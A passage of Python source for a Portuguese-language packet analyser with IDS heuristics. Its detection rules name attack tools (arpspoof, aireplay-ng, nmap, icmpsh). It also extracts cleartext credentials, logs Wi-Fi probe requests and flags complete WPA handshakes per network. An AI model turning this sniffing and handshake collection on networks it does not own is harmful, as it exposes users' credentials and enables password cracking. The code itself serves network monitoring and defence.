        if k == "proto":
            return no[1] in p["protos"]
        if k == "existe":
            return any(v not in (0, None, "", [], False) for v in CAMPOS_FILTRO[no[1]](p))
        _, campo, op, valor = no
        vals = CAMPOS_FILTRO[campo](p)
        if op == "!=":
            return bool(vals) and not any(self._cmp(campo, v, "==", valor) for v in vals)
        return any(self._cmp(campo, v, op, valor) for v in vals)

    @staticmethod
    def _cmp(campo, v, op, valor):
        if op == "contains":
            return str(valor).lower() in str(v).lower()
        if op == "matches":
            return re.search(valor, str(v), re.I) is not None
        if campo in CAMPOS_IP and "/" in valor:
            try:
                return ipaddress.ip_address(v) in ipaddress.ip_network(valor, strict=False)
            except ValueError:
                return False
        try:
            a, b = float(v), float(int(valor, 0) if re.fullmatch(r"0x[0-9a-fA-F]+", valor) else valor)
        except (TypeError, ValueError):
            a, b = str(v).lower(), str(valor).lower()
            if op in ("==", "!="):
                return a == b
        return {"==": a == b, ">": a > b, "<": a < b, ">=": a >= b, "<=": a <= b}.get(op, False)


def preparar_busca(busca, modo):
    """Converte a busca (ASCII ou HEX) em bytes. Retorna None se vazia."""
    if not busca:
        return None
    if modo == "hex":
        limpo = re.sub(r"[\s:,\-]|0x", "", busca, flags=re.I)
        if not limpo or len(limpo) % 2 or not re.fullmatch(r"[0-9a-fA-F]+", limpo):
            raise ErroFiltro("Busca HEX inválida (use pares de dígitos hex, ex.: 47 45 54 ou 474554)")
        return ("hex", bytes.fromhex(limpo))
    return ("ascii", busca.encode("utf-8").lower())


# =============================================================================
#  ESTATÍSTICAS E DETECÇÃO DE AMEAÇAS
# =============================================================================


class Estatisticas:
    def __init__(self):
        self.total = 0
        self.bytes = 0
        self.inicio = None
        self.ultimo = None
        self.c = collections.defaultdict(collections.Counter)
        self.conversas = collections.defaultdict(lambda: [0, 0])
        self.linha_tempo = collections.OrderedDict()

    def atualizar(self, p):
        self.total += 1
        self.bytes += p["tamanho"]
        if self.inicio is None:
            self.inicio = p["ts"]
        self.ultimo = p["ts"]
        r = p["resumo"]
        c = self.c
        c["protocolos"][p["protocolo"]] += 1
        l4 = p["camadas"].get("l4", {}).get("protocolo")
        l3 = p["camadas"].get("l3", {}).get("protocolo")
        c["transporte"][l4 or "(sem L4)"] += 1
        c["rede"][l3 or "(sem L3)"] += 1
        l2 = p["camadas"].get("l2", {}).get("campos", {})
        if l2.get("mac_origem"):
            c["macs"][l2["mac_origem"]] += 1
        if l2.get("ethertype_nome"):
            c["ethertypes"][l2["ethertype_nome"]] += 1
        if l3 in ("IPv4", "IPv6"):
            c["ip_origem"][r["ip_src"]] += 1
            c["ip_destino"][r["ip_dst"]] += 1
            c["ips"][r["ip_src"]] += 1
            c["ips"][r["ip_dst"]] += 1
            if r.get("ttl") is not None:
                c["ttl"][r["ttl"]] += 1
            a, b = sorted([r["ip_src"], r["ip_dst"]])
            conv = self.conversas[(a, b)]
            conv[0] += 1
            conv[1] += p["tamanho"]
        if r.get("porta_dst") is not None:
            c["portas_destino"][r["porta_dst"]] += 1
            c["portas"][r["porta_dst"]] += 1
            c["portas"][r["porta_src"]] += 1
            c["portas_servico"][min(r["porta_src"], r["porta_dst"])] += 1
        if l4 == "TCP":
            c["flags_tcp"][r["flags"]] += 1
        t = p["tamanho"]
        faixa = ("0-64" if t <= 64 else "65-128" if t <= 128 else "129-256" if t <= 256 else
                 "257-512" if t <= 512 else "513-1024" if t <= 1024 else "1025-1518" if t <= 1518 else "> 1518")
        c["tamanhos"][faixa] += 1
        l7 = p["camadas"].get("l7", {})
        f7 = l7.get("campos", {})
        if "dns" in p["protos"] and f7.get("tipo_mensagem") == "Consulta":
            for q in f7.get("consultas", []):
                c["dns_dominios"][q["nome"]] += 1
        if "http" in p["protos"]:
            if f7.get("host"):
                c["http_hosts"][f7["host"]] += 1
            if f7.get("user_agent"):
                c["user_agents"][f7["user_agent"]] += 1
            if f7.get("status"):
                c["http_status"][str(f7["status"])] += 1
        if f7.get("sni"):
            c["tls_sni"][f7["sni"]] += 1
        seg = int(p["ts"])
        lt = self.linha_tempo.setdefault(seg, [0, 0])
        lt[0] += 1
        lt[1] += p["tamanho"]
        while len(self.linha_tempo) > 900:
            self.linha_tempo.popitem(last=False)

    def para_dict(self, top=10, streams=None, alertas=None, arp=None):
        dur = (self.ultimo - self.inicio) if self.inicio else 0
        tops = {k: [[str(a), b] for a, b in v.most_common(top)] for k, v in self.c.items()}
        agora = int(time.time())
        ult = max(self.linha_tempo) if self.linha_tempo else agora
        fim = agora if agora - ult < 120 else ult  # captura ao vivo x arquivo antigo
        lt = [[s, *self.linha_tempo.get(s, [0, 0])] for s in range(fim - 59, fim + 1)]
        convs = sorted(self.conversas.items(), key=lambda kv: -kv[1][1])[:top]
        d = {
            "total_pacotes": self.total, "total_bytes": self.bytes, "duracao_s": round(dur, 3),
            "pps_medio": round(self.total / dur, 2) if dur > 0 else self.total,
            "bps_medio": round(self.bytes * 8 / dur, 1) if dur > 0 else 0,
            "pps_atual": self.linha_tempo.get(agora - 1, [0])[0],
            "inicio": fmt_ts(self.inicio) if self.inicio else None,
            "fim": fmt_ts(self.ultimo) if self.ultimo else None,
            "ips_unicos": len(self.c["ips"]), "portas_unicas": len(self.c["portas"]),
            "macs_unicos": len(self.c["macs"]), "protocolos_detectados": len(self.c["protocolos"]),
            "lista_protocolos": sorted(self.c["protocolos"]),
            "top": tops, "linha_tempo": lt,
            "conversas": [{"a": a, "b": b, "pacotes": v[0], "bytes": v[1]} for (a, b), v in convs],
        }
        if streams is not None:
            d["streams_tcp"] = streams
        if alertas is not None:
            d["alertas_por_severidade"] = dict(collections.Counter(a["severidade"] for a in alertas))
            d["total_alertas"] = len(alertas)
        if arp is not None:
            d["tabela_arp"] = arp
        return d


def _tipo_credencial(cred):
    m = re.match(r"(HTTP Basic Auth|Formulário HTTP|\S+ (?:PASS|LOGIN|AUTH PLAIN))", cred)
    return m.group(1) if m else "outro"


class Detector:
    """Heurísticas leves de IDS (inspiradas em regras Snort/Suricata/Zeek)."""

    def __init__(self):
        self.syns = collections.defaultdict(collections.deque)
        self.arp = {}
        self.arp_conflitos = set()
        self.deauth = collections.defaultdict(collections.deque)
        self.ssids = {}
        self.emitidos = {}
        self.prox = 1
        self.credenciais = []

    def _alerta(self, p, sev, tipo, msg, chave, mitre="", janela=60):
        ult = self.emitidos.get(chave)
        if ult is not None and p["ts"] - ult < janela:
            return None
        self.emitidos[chave] = p["ts"]
        a = {"id": self.prox, "ts": p["ts"], "timestamp": p["timestamp"], "severidade": sev,
             "tipo": tipo, "mensagem": msg, "pacote_id": p["id"],
             "origem": p["resumo"].get("ip_src"), "destino": p["resumo"].get("ip_dst"), "mitre_attack": mitre}
        self.prox += 1
        return a

    def analisar(self, p, raw):
        out = []
        add = lambda a: a and out.append(a)
        r = p["resumo"]
        l3 = p["camadas"].get("l3", {})
        l4 = p["camadas"].get("l4", {})
        l7 = p["camadas"].get("l7", {})
        f4, f7 = l4.get("campos", {}), l7.get("campos", {})
        # --- ARP spoofing / conflito
        if l3.get("protocolo") == "ARP":
            ip, mac = l3["campos"]["ip_remetente"], l3["campos"]["mac_remetente"]
            if ip != "0.0.0.0":
                ant = self.arp.get(ip)
                if ant and ant != mac:
                    self.arp_conflitos.add(ip)
                    add(self._alerta(p, "ALTA", "ARP Spoofing / conflito de IP",
                                     f"IP {ip} anunciado por {mac}, mas antes pertencia a {ant}. Possível MITM (arpspoof/ettercap/bettercap).",
                                     ("arp", ip, mac), "T1557.002"))
                self.arp[ip] = mac
        # --- Wi-Fi (modo monitor)
        l2w = p["camadas"].get("l2", {}).get("campos", {})
        if "wlan" in p["protos"] and l2w.get("tipo_quadro") == "Gerenciamento":
            subw = l2w.get("subtipo")
            if subw in ("Deauthentication", "Disassociation"):
                chv = l2w.get("bssid") or l2w.get("mac_origem")
                dqw = self.deauth[chv]
                dqw.append(p["ts"])
                while dqw and p["ts"] - dqw[0] > 10:
                    dqw.popleft()
                if len(dqw) >= 15:
                    add(self._alerta(p, "ALTA", "Deauth flood (ataque de desautenticação Wi-Fi)",
                                     f"{len(dqw)} quadros {subw} em 10 s na rede {chv}. Assinatura de aireplay-ng --deauth / mdk4.",
                                     ("deauth", chv), "T1498"))
            elif subw in ("Beacon", "Probe Response") and l2w.get("ssid") and l2w.get("bssid"):
                mapa = self.ssids.setdefault(l2w["ssid"], {})
                mapa[l2w["bssid"]] = l2w.get("seguranca")
                if len({v for v in mapa.values() if v}) > 1:
                    add(self._alerta(p, "MEDIA", "Possível Evil Twin (mesmo SSID, segurança diferente)",
                                     f"SSID \"{l2w['ssid']}\" anunciado por {len(mapa)} BSSIDs com segurança diferente: "
                                     + ", ".join(f"{b}={v}" for b, v in mapa.items()), ("twin", l2w["ssid"]), "T1557"))
        # --- TCP: varreduras
        if l4.get("protocolo") == "TCP":
            bits = p.get("_flags_bits", 0)
            if bits & 0x3F == 0x02:  # SYN puro
                dq = self.syns[r["ip_src"]]
                dq.append((p["ts"], r["ip_dst"], r["porta_dst"]))
                while dq and p["ts"] - dq[0][0] > 10:
                    dq.popleft()
                alvos = {(d, pt) for _, d, pt in dq}
                if len(alvos) >= 15:
                    portas = sorted({pt for _, pt in alvos})
                    add(self._alerta(p, "ALTA", "Varredura de portas (port scan)",
                                     f"{r['ip_src']} enviou SYN para {len(alvos)} portas distintas em 10 s "
                                     f"(ex.: {', '.join(map(str, portas[:12]))}...). Assinatura de nmap -sS/-sT.",
                                     ("scan", r["ip_src"]), "T1046"))
            elif bits & 0x3F == 0:
                add(self._alerta(p, "ALTA", "TCP NULL scan", f"Segmento TCP sem flags de {r['ip_src']} (nmap -sN).", ("null", r["ip_src"]), "T1046"))
            elif bits & 0x29 == 0x29 and not bits & 0x10:
                add(self._alerta(p, "ALTA", "TCP XMAS scan", f"Flags FIN+PSH+URG de {r['ip_src']} (nmap -sX).", ("xmas", r["ip_src"]), "T1046"))
            elif bits & 0x3F == 0x01:
                add(self._alerta(p, "MEDIA", "TCP FIN scan", f"FIN isolado sem ACK de {r['ip_src']} (nmap -sF).", ("fin", r["ip_src"]), "T1046"))
            if bits & 0x02 and not bits & 0x10 and r["porta_dst"] in PORTAS_SUSPEITAS:
                add(self._alerta(p, "MEDIA", "Conexão para porta suspeita",
                                 f"{r['ip_src']} → {r['ip_dst']}:{r['porta_dst']} — {PORTAS_SUSPEITAS[r['porta_dst']]}.",
                                 ("porta", r["ip_src"], r["ip_dst"], r["porta_dst"]), "T1571"))
        if l4.get("protocolo") == "UDP" and r["porta_dst"] in PORTAS_SUSPEITAS:
            add(self._alerta(p, "BAIXA", "Tráfego UDP para porta suspeita",
                             f"{r['ip_src']} → {r['ip_dst']}:{r['porta_dst']} — {PORTAS_SUSPEITAS[r['porta_dst']]}.",
                             ("uporta", r["ip_src"], r["porta_dst"]), "T1571"))
        # --- ICMP com payload grande (túnel ICMP / exfiltração)
        if l4.get("protocolo") == "ICMP" and f4.get("tipo") in (0, 8) and (p.get("payload_tamanho") or 0) > 600:
            add(self._alerta(p, "MEDIA", "ICMP com payload grande",
                             f"Echo com {p['payload_tamanho']} bytes de dados ({r['ip_src']} → {r['ip_dst']}). Possível túnel ICMP (ptunnel/icmpsh).",
                             ("icmpbig", r["ip_src"]), "T1095"))
        # --- DNS tunneling (heurística de tamanho + entropia)
        if "dns" in p["protos"] and f7.get("tipo_mensagem") == "Consulta":
            for q in f7.get("consultas", []):
                nome = q["nome"]
                maior = max(nome.split("."), key=len) if nome else ""
                if len(maior) >= 40 or len(nome) >= 100 or (len(maior) >= 25 and entropia(maior) > 3.8):
                    add(self._alerta(p, "MEDIA", "Possível DNS tunneling",
                                     f"Consulta com rótulo longo/alta entropia ({len(maior)} chars, H={entropia(maior):.2f}): {nome[:90]}",
                                     ("dnstun", r["ip_src"]), "T1071.004"))
        # --- Credenciais em texto claro
        cred = self._credenciais(p, raw, l7)
        if cred:
            if len(self.credenciais) < 2000:
                self.credenciais.append({"timestamp": p["timestamp"], "pacote_id": p["id"], "tipo": _tipo_credencial(cred),
                                         "protocolo": l7.get("protocolo"), "origem": r["ip_src"],
                                         "destino": f"{r['ip_dst']}:{r.get('porta_dst')}", "valor_mascarado": cred})
            add(self._alerta(p, "ALTA", "Credencial em texto claro",
                             f"{cred} — {r['ip_src']} → {r['ip_dst']}:{r.get('porta_dst')}. Migre para protocolo cifrado (HTTPS/SFTP/IMAPS).",
                             ("cred", r["ip_src"], r["ip_dst"], r.get("porta_dst"), p["id"]), "T1040"))
        # --- Protocolos legados / inseguros
        nome7 = l7.get("protocolo", "")
        if nome7 in ("Telnet", "FTP", "POP3", "IMAP") and f7.get("tipo") == "Comando":
            add(self._alerta(p, "BAIXA", "Protocolo legado sem criptografia",
                             f"{nome7} em uso entre {r['ip_src']} e {r['ip_dst']}.", ("legado", nome7, r["ip_src"], r["ip_dst"]), "T1040", 300))
        if "tls" in p["protos"]:
            v = f7.get("versao_negociada") or f7.get("versao_max")
            if v in ("SSL 3.0", "TLS 1.0", "TLS 1.1"):
                add(self._alerta(p, "MEDIA", "TLS obsoleto", f"Versão {v} negociada/oferecida por {r['ip_src']} (vulnerável a POODLE/BEAST).",
                                 ("tlsold", r["ip_src"], r["ip_dst"]), ""))
        if nome7 == "SMB" and f7.get("versao") == "SMB1":
            add(self._alerta(p, "MEDIA", "SMBv1 em uso", f"SMBv1 entre {r['ip_src']} e {r['ip_dst']} (EternalBlue/WannaCry).", ("smb1", r["ip_src"]), "T1210"))
        return out

    @staticmethod
    def _credenciais(p, raw, l7):
        nome, f7 = l7.get("protocolo"), l7.get("campos", {})
        if not nome or p.get("payload_offset") is None:
            return None
        payload = raw[p["payload_offset"]:p["payload_offset"] + p["payload_tamanho"]]
        txt = payload.decode("latin-1", "replace")
        if nome in ("HTTP", "Dados"):
            m = re.search(r"(?im)^authorization:\s*basic\s+([A-Za-z0-9+/=]+)", txt)
            if m:
                try:
                    u, _, s = base64.b64decode(m.group(1)).decode("latin-1").partition(":")
                    return f"HTTP Basic Auth: usuário='{u}' senha={mascarar(s)}"
                except (ValueError, UnicodeError):
                    return "HTTP Basic Auth (não decodificável)"
            m = re.search(r"(?i)(?:^|[&\r\n?])(pass(?:word|wd)?|senha|pwd)=([^&\s]+)", txt)
            if m:
                u = re.search(r"(?i)(?:^|[&\r\n?])(user(?:name)?|usuario|login|email)=([^&\s]+)", txt)
                return (f"Formulário HTTP: {u.group(1)}='{urllib.parse.unquote_plus(u.group(2))}' " if u else "Formulário HTTP: ") + \
                    f"{m.group(1)}={mascarar(urllib.parse.unquote_plus(m.group(2)))}"
        if nome in ("FTP", "POP3", "SMTP", "IMAP", "Telnet"):
            m = re.search(r"(?im)^PASS\s+(\S+)", txt)
            if m:
                return f"{nome} PASS {mascarar(m.group(1))}"
            m = re.search(r"(?im)^\S+\s+LOGIN\s+(\S+)\s+(\S+)", txt)
            if m:
                return f"{nome} LOGIN usuário='{m.group(1)}' senha={mascarar(m.group(2))}"
            m = re.search(r"(?im)^AUTH\s+PLAIN\s+(\S+)", txt)
            if m:
                return f"{nome} AUTH PLAIN (base64 de usuário+senha)"
        return None


# =============================================================================
#  ANALISADOR (estado: pacotes, streams TCP, DNS, alertas)
# =============================================================================


class Coletor:
    """Agrega, por sessão, os artefatos que compõem a LEITURA FINAL."""
    LIM = 5000

    def __init__(self):
        self.dns = {}
        self.http = {}
        self.tls_cli = {}
        self.tls_srv = {}
        self.banners = {}
        self.dhcp = {}
        self.wifi = {}
        self.probes = {}
        self.eapol = {}

    @staticmethod
    def _end(ip, porta):
        return f"{ip}:{porta}" if porta is not None else str(ip)

    def atualizar(self, p):
        c = p["camadas"]
        l2 = c.get("l2", {}).get("campos", {})
        l7c = c.get("l7")
        r = p["resumo"]
        if "wlan" in p["protos"]:
            self._wifi(p, l2)
        if not l7c:
            return
        f, nome = l7c.get("campos", {}), l7c.get("protocolo", "")
        orig, dest = self._end(r.get("ip_src"), r.get("porta_src")), self._end(r.get("ip_dst"), r.get("porta_dst"))
        if "dns" in p["protos"]:
            self._dns(p, f, nome, r)
        elif nome == "HTTP" and f.get("tipo") == "Requisição":
            k = (r.get("ip_src"), f.get("metodo"), f.get("host", ""), f.get("uri", ""), f.get("user_agent", ""))
            e = self.http.get(k)
            if e is None and len(self.http) < self.LIM:
                e = self.http[k] = {"primeiro": p["timestamp"], "origem": r.get("ip_src"), "destino": dest,
                                    "metodo": k[1], "host": k[2], "caminho": k[3], "user_agent": k[4],
                                    "url": f"http://{k[2]}{k[3]}" if k[2] else k[3], "vezes": 0}
            if e:
                e["vezes"] += 1
        elif "tls" in p["protos"]:
            if f.get("ja3_hash") or f.get("sni"):
                k = (f.get("sni") or "", f.get("ja3_hash", ""), r.get("ip_dst"))
                e = self.tls_cli.get(k)
                if e is None and len(self.tls_cli) < self.LIM:
                    e = self.tls_cli[k] = {"primeiro": p["timestamp"], "sni": k[0], "servidor": dest, "clientes": [],
                                           "versao_max": f.get("versao_max", ""), "versoes_suportadas": f.get("versoes_suportadas", []),
                                           "alpn": f.get("alpn", []), "ja3": f.get("ja3", ""), "ja3_hash": k[1], "vezes": 0}
                if e:
                    e["vezes"] += 1
                    if r.get("ip_src") not in e["clientes"] and len(e["clientes"]) < 50:
                        e["clientes"].append(r.get("ip_src"))
            if f.get("versao_negociada"):
                k = (orig, f.get("versao_negociada"), f.get("cifra_escolhida", ""), f.get("ja3s_hash", ""))
                e = self.tls_srv.get(k)
                if e is None and len(self.tls_srv) < self.LIM:
                    e = self.tls_srv[k] = {"servidor": orig, "versao_negociada": k[1], "cifra": k[2], "ja3s_hash": k[3], "vezes": 0}
                if e:
                    e["vezes"] += 1
        elif nome == "SSH" and f.get("banner"):
            self._banner("SSH", orig, f["banner"], p)
        elif nome in ("FTP", "SMTP", "POP3", "IMAP") and f.get("tipo") == "Resposta" and f.get("codigo") == 220:
            self._banner(nome, orig, f.get("mensagem", ""), p)
        elif nome == "DHCP":
            mac = f.get("mac_cliente")
            e = self.dhcp.get(mac)
            if e is None and len(self.dhcp) < self.LIM:
                e = self.dhcp[mac] = {"mac": mac, "fabricante": fabricante(mac or ""), "hostname": "", "vendor_class": "",
                                      "ip": "", "mensagens": [], "primeiro": p["timestamp"]}
            if e:
                for k_src, k_dst in (("hostname", "hostname"), ("vendor_class", "vendor_class")):
                    if f.get(k_src):
                        e[k_dst] = f[k_src]
                ip = f.get("ip_solicitado") or (f.get("ip_oferecido") if f.get("ip_oferecido") not in (None, "0.0.0.0") else "")
                if ip:
                    e["ip"] = ip
                t = f.get("tipo_mensagem")
                if t and t not in e["mensagens"]:
                    e["mensagens"].append(t)

    def _banner(self, proto, orig, banner, p):
        k = (proto, orig, banner)
        if k not in self.banners and len(self.banners) < self.LIM:
            self.banners[k] = {"protocolo": proto, "servidor": orig, "banner": banner, "primeiro": p["timestamp"]}

    def _dns(self, p, f, nome, r):
        cons = f.get("consultas") or [{}]
        q = cons[0]
        if not q.get("nome"):
            return
        k = (q["nome"], q.get("tipo", "?"))
        e = self.dns.get(k)
        if e is None:
            if len(self.dns) >= self.LIM:
                return
            e = self.dns[k] = {"nome": k[0], "tipo": k[1], "protocolo": nome, "consultas": 0, "respostas": [],
                               "rcode": "", "clientes": [], "primeiro": p["timestamp"]}
        if f.get("tipo_mensagem") == "Consulta":
            e["consultas"] += 1
            if r.get("ip_src") not in e["clientes"] and len(e["clientes"]) < 30:
                e["clientes"].append(r.get("ip_src"))
        else:
            e["rcode"] = f.get("rcode", "")
            for a in f.get("respostas", []):
                v = str(a.get("dado"))
                if a.get("secao") == "resposta" and v not in e["respostas"] and len(e["respostas"]) < 20:
                    e["respostas"].append(v)

    def _wifi(self, p, l2):
        bssid, sub = l2.get("bssid"), l2.get("subtipo")
        if bssid and bssid != "ff:ff:ff:ff:ff:ff":
            e = self.wifi.get(bssid)
            if e is None and len(self.wifi) < self.LIM:
                e = self.wifi[bssid] = {"bssid": bssid, "ssid": "", "fabricante": l2.get("fabricante_bssid", ""), "canal_rede": None,
                                        "canal_estimado": False, "ouvida_nos_canais": [],
                                        "seguranca": "", "sinal_dbm": None, "sinal_max_dbm": None, "beacons": 0,
                                        "quadros": 0, "dados_cripto": 0, "estacoes": [], "primeiro": p["timestamp"], "ultimo": ""}
            if e:
                e["quadros"] += 1
                e["ultimo"] = p["timestamp"]
                if sub in ("Beacon", "Probe Response"):
                    e["beacons"] += 1
                    for k in ("ssid", "seguranca"):
                        if l2.get(k) not in (None, ""):
                            e[k] = l2[k]
                    cr = l2.get("canal_rede")
                    if cr and (not l2.get("canal_rede_estimado") or e["canal_rede"] is None or e["canal_estimado"]):
                        e["canal_rede"], e["canal_estimado"] = cr, bool(l2.get("canal_rede_estimado"))
                    cc = l2.get("canal_captura")
                    if cc and cc not in e["ouvida_nos_canais"] and len(e["ouvida_nos_canais"]) < 30:
                        e["ouvida_nos_canais"] = sorted(e["ouvida_nos_canais"] + [cc])
                    s = l2.get("sinal_dbm")
                    if s is not None:
                        e["sinal_dbm"] = s
                        e["sinal_max_dbm"] = s if e["sinal_max_dbm"] is None else max(e["sinal_max_dbm"], s)
                if l2.get("tipo_quadro") == "Dados":
                    if l2.get("protegido"):
                        e["dados_cripto"] += 1
                    for m in (l2.get("mac_origem"), l2.get("mac_destino")):
                        if m and m != bssid and tipo_mac(m) == "Unicast" and m not in e["estacoes"] and len(e["estacoes"]) < 200:
                            e["estacoes"].append(m)
        if sub == "Probe Request" and l2.get("mac_origem"):
            sta = l2["mac_origem"]
            e = self.probes.get(sta)
            if e is None and len(self.probes) < self.LIM:
                e = self.probes[sta] = {"estacao": sta, "fabricante": l2.get("fabricante_origem", ""), "ssids_procurados": [], "quadros": 0}
            if e:
                e["quadros"] += 1
                ss = l2.get("ssid")
                if ss and ss != "(oculto)" and ss not in e["ssids_procurados"] and len(e["ssids_procurados"]) < 50:
                    e["ssids_procurados"].append(ss)
        msg = l2.get("eapol_mensagem")
        if msg and bssid:
            sa, da = l2.get("mac_origem"), l2.get("mac_destino")
            sta = da if sa == bssid else sa
            k = (bssid, sta)
            e = self.eapol.get(k)
            if e is None and len(self.eapol) < self.LIM:
                e = self.eapol[k] = {"bssid": bssid, "estacao": sta, "mensagens": [], "quadros": 0,
                                     "primeiro": p["timestamp"], "ultimo": ""}
            if e:
                e["quadros"] += 1
                e["ultimo"] = p["timestamp"]
                m = msg.split()[0]
                if m not in e["mensagens"]:
                    e["mensagens"] = sorted(e["mensagens"] + [m])

    def redes_wifi(self):
        return sorted(self.wifi.values(), key=lambda x: (-(x["sinal_dbm"] if x["sinal_dbm"] is not None else -999), -x["quadros"]))

    def para_dict(self):
        eap = []
        for e in self.eapol.values():
            d = dict(e)
            d["completo"] = all(f"M{i}" in e["mensagens"] for i in range(1, 5))
            d["ssid"] = self.wifi.get(e["bssid"], {}).get("ssid", "")
            eap.append(d)
        return {
            "dns": sorted(self.dns.values(), key=lambda x: (-x["consultas"], x["nome"])),
            "http": sorted(self.http.values(), key=lambda x: x["primeiro"]),
            "tls_clientes": sorted(self.tls_cli.values(), key=lambda x: -x["vezes"]),
            "tls_servidores": sorted(self.tls_srv.values(), key=lambda x: -x["vezes"]),
            "banners": list(self.banners.values()),
            "dhcp": list(self.dhcp.values()),
            "wifi_redes": self.redes_wifi(),
            "wifi_probes": sorted(self.probes.values(), key=lambda x: -x["quadros"]),
            "eapol": sorted(eap, key=lambda x: (not x["completo"], x["bssid"])),
        }


class Analisador:
    def __init__(self, max_pacotes=50000):
        self.trava = threading.RLock()
        self.decod = Decodificador()
        self.max = max_pacotes
        self.alvo = frozenset()
        self.reset()

    def definir_alvo(self, macs):
        lista = normalizar_alvos(macs)
        with self.trava:
            self.alvo = frozenset(lista)
        return sorted(lista)

    def reset(self):
        with self.trava:
            self.pacotes = collections.deque()
            self.por_id = {}
            self.prox_id = 1
            self.stats = Estatisticas()
            self.streams = {}
            self.dns_pend = {}
            self.alertas = []
            self.detector = Detector()
            self.coletor = Coletor()
            self.descartados_alvo = 0
            self.radio = (None, 0.0)

    def processar(self, raw, linktype, ts, tam):
        p = self.decod.decodificar(raw, linktype, ts, tam)
        fr = p["camadas"].get("l2", {}).get("campos", {}).get("freq_mhz")
        if fr:
            self.radio = (fr, time.time())
        alvo = self.alvo
        if alvo and not (macs_do_pacote(p) & alvo):
            with self.trava:
                self.descartados_alvo += 1
            return None, []
        if p.get("payload_offset") is not None and p["payload_tamanho"]:
            o = p["payload_offset"]
            p["_raw_payload_preview"] = ascii_legivel(raw[o:o + p["payload_tamanho"]], 96)
        with self.trava:
            p["id"] = self.prox_id
            self.prox_id += 1
            self._stream_tcp(p)
            self._tempo_dns(p)
            self.decod.resumir(p)
            p.pop("_raw_payload_preview", None)
            novos = self.detector.analisar(p, raw)
            for a in novos:
                p["alertas"].append(a["tipo"])
                self.alertas.append(a)
            p.pop("_flags_bits", None)
            p["_raw"] = raw
            self.stats.atualizar(p)
            self.coletor.atualizar(p)
            self.pacotes.append(p)
            self.por_id[p["id"]] = p
            while len(self.pacotes) > self.max:
                velho = self.pacotes.popleft()
                self.por_id.pop(velho["id"], None)
        return p, novos

    def _stream_tcp(self, p):
        l4 = p["camadas"].get("l4")
        if not l4 or l4["protocolo"] != "TCP":
            return
        f = l4["campos"]
        l3 = p["camadas"]["l3"]["campos"]
        a, b = (l3["ip_origem"], f["porta_origem"]), (l3["ip_destino"], f["porta_destino"])
        chave = (a, b) if a <= b else (b, a)
        st = self.streams.get(chave)
        bits = p.get("_flags_bits", 0)
        if st is None or (bits & 0x12 == 0x02 and st["estado"] in ("FECHADA", "RESETADA") and p["ts"] - st["fim_ts"] > 1):
            st = {"id": len(self.streams), "cliente": f"{a[0]}:{a[1]}", "servidor": f"{b[0]}:{b[1]}",
                  "pacotes": 0, "bytes": 0, "payload_bytes": 0, "flags": collections.Counter(),
                  "estado": "NOVA", "inicio": p["timestamp"], "inicio_ts": p["ts"], "fim_ts": p["ts"], "isn": {},
                  "l7": ""}
            if not (bits & 0x12 == 0x02):
                st["cliente"], st["servidor"] = (f"{b[0]}:{b[1]}", f"{a[0]}:{a[1]}") if f["porta_origem"] < f["porta_destino"] else (st["cliente"], st["servidor"])
            self.streams[chave] = st
        st["pacotes"] += 1
        st["bytes"] += p["tamanho"]
        st["payload_bytes"] += f["tam_payload"]
        st["fim_ts"] = p["ts"]
        st["flags"][f["flags"]] += 1
        dir_ = (a, b)
        inv = (b, a)
        if dir_ not in st["isn"]:
            st["isn"][dir_] = f["seq"]
        f["seq_rel"] = (f["seq"] - st["isn"][dir_]) & 0xFFFFFFFF
        if f["ack_flag"] and inv in st["isn"]:
            f["ack_rel"] = (f["ack"] - st["isn"][inv]) & 0xFFFFFFFF
        f["stream"] = st["id"]
        if bits & 0x04:
            st["estado"] = "RESETADA"
        elif bits & 0x01:
            st["estado"] = "FECHANDO" if st["estado"] != "FECHANDO" else "FECHADA"
        elif bits & 0x12 == 0x12:
            st["estado"] = "SYN-ACK"
        elif bits & 0x02:
            st["estado"] = "SYN"
        elif st["estado"] in ("SYN-ACK", "NOVA", "SYN") and bits & 0x10:
            st["estado"] = "ESTABELECIDA"
        if p["camadas"].get("l7") and p["camadas"]["l7"]["protocolo"] != "Dados" and not st["l7"]:
            st["l7"] = p["camadas"]["l7"]["protocolo"]

    def _tempo_dns(self, p):
        if "dns" not in p["protos"]:
            return
        f = p["camadas"]["l7"]["campos"]
        r = p["camadas"].get("l3", {}).get("campos", {})
        l4 = p["camadas"]["l4"]["campos"]
        if f["tipo_mensagem"] == "Consulta":
            self.dns_pend[(f["id_transacao"], r.get("ip_origem"), l4["porta_origem"])] = (p["ts"], p["id"])
            if len(self.dns_pend) > 5000:
                self.dns_pend.pop(next(iter(self.dns_pend)))
        else:
            k = (f["id_transacao"], r.get("ip_destino"), l4["porta_destino"])
            if k in self.dns_pend:
                t0, pid = self.dns_pend.pop(k)
                f["tempo_resposta_ms"] = round((p["ts"] - t0) * 1000, 3)
                f["consulta_pacote"] = pid

    # ----------------------------------------------------------- consultas
    @staticmethod
    def publico(p, com_hex=False):
        d = {k: v for k, v in p.items() if not k.startswith("_")}
        if com_hex:
            d["hex"] = p["_raw"].hex()
        return d

    def consultar(self, filtro=None, busca=None, desde=0, limite=5000, recentes=True, com_hex=False):
        with self.trava:
            if desde and self.pacotes:
                ini = max(0, desde - self.pacotes[0]["id"] + 1)
                itens = list(itertools.islice(self.pacotes, ini, None))
            else:
                itens = list(self.pacotes)
            ultimo = self.pacotes[-1]["id"] if self.pacotes else desde
        if recentes:
            itens.reverse()
        out = []
        for p in itens:
            if filtro and not filtro(p):
                continue
            if busca:
                raw = p["_raw"]
                if (busca[1] not in raw) if busca[0] == "hex" else (busca[1] not in raw.lower()):
                    continue
            out.append(self.publico(p, com_hex))
            if len(out) >= limite:
                break
        if recentes:
            out.reverse()
        return out, ultimo

    def obter(self, pid):
        with self.trava:
            p = self.por_id.get(pid)
            return self.publico(p, True) if p else None

    def lista_streams(self, top=30):
        with self.trava:
            sts = sorted(self.streams.values(), key=lambda s: -s["bytes"])[:top]
            return [{"id": s["id"], "cliente": s["cliente"], "servidor": s["servidor"], "pacotes": s["pacotes"],
                     "bytes": s["bytes"], "payload_bytes": s["payload_bytes"], "estado": s["estado"],
                     "l7": s["l7"], "inicio": s["inicio"], "duracao_s": round(s["fim_ts"] - s["inicio_ts"], 3),
                     "flags": dict(s["flags"])} for s in sts]

    def estatisticas(self, top=10):
        with self.trava:
            arp = [{"ip": ip, "mac": mac, "fabricante": fabricante(mac), "conflito": ip in self.detector.arp_conflitos}
                   for ip, mac in sorted(self.detector.arp.items())]
            return self.stats.para_dict(top, self.lista_streams(15), self.alertas, arp)

    def alertas_desde(self, ident=0):
        with self.trava:
